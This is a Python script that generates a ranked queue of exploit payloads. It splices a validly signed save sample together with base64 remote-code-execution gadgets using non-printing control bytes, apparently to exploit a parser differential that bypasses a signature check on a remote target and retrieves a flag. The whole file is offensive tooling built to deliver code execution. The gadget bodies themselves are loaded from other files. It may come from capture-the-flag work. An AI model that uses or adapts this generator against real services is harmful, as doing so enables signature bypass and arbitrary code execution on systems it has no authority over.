#!/usr/bin/env python3
"""Build a compact queue for inner control-byte parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any, Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-control-byte-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    control = str(rec.get("control", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if control in {"nul", "lf", "crlf", "vt", "ff"}:
        value += 55
    if pattern in {"valid_inner_ctl_rce_inner", "valid_b64_ctl_rce_b64_ctl_digest", "json_valid_ctl_rce_inner"}:
        value += 60
    if pattern in {"rce_inner_ctl_valid_inner", "ctl_rce_inner_ctl_valid_inner"}:
        value += 30
    value -= int(rec.get("body_len", 0)) // 500
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"control:{rec.get('control')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    valid_inner = valid_b64 + valid_digest
    controls = [
        ("nul", b"\x00"),
        ("soh", b"\x01"),
        ("bel", b"\x07"),
        ("bs", b"\x08"),
        ("lf", b"\x0a"),
        ("vt", b"\x0b"),
        ("ff", b"\x0c"),
        ("cr", b"\x0d"),
        ("crlf", b"\x0d\x0a"),
        ("esc", b"\x1b"),
        ("del", b"\x7f"),
    ]

    def patterns(control: bytes) -> list[tuple[str, Callable[[bytes], bytes]]]:
        return [
            ("valid_inner_ctl_rce_inner", lambda r: valid_inner + control + r + valid_digest),
            ("rce_inner_ctl_valid_inner", lambda r: r + valid_digest + control + valid_inner),
            ("valid_b64_ctl_rce_b64_ctl_digest", lambda r: valid_b64 + control + r + control + valid_digest),
            ("kv_valid_ctl_rce", lambda r: b"save=" + valid_b64 + b"&sig=" + valid_digest + control + b"save=" + r + b"&sig=" + valid_digest),
            ("json_valid_ctl_rce_inner", lambda r: b'{"save":"' + valid_b64 + b'","sig":"' + valid_digest + b'"}' + control + r + valid_digest),
            ("ctl_rce_inner_ctl_valid_inner", lambda r: control + r + valid_digest + control + valid_inner),
        ]

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for control_name, control in controls:
            for pattern_name, builder in patterns(control):
                inner = builder(rce_b64)
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{pattern_name}_{control_name}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_control_byte",
                        "rce_variant": variant_name,
                        "pattern": pattern_name,
                        "control": control_name,
                        "control_hex": control.hex(),
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample plus RCE base64 segment separated by non-printing inner bytes",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_control_byte_rank"] = idx
        rec["inner_control_byte_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "controls": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("controls", str(rec.get("control"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
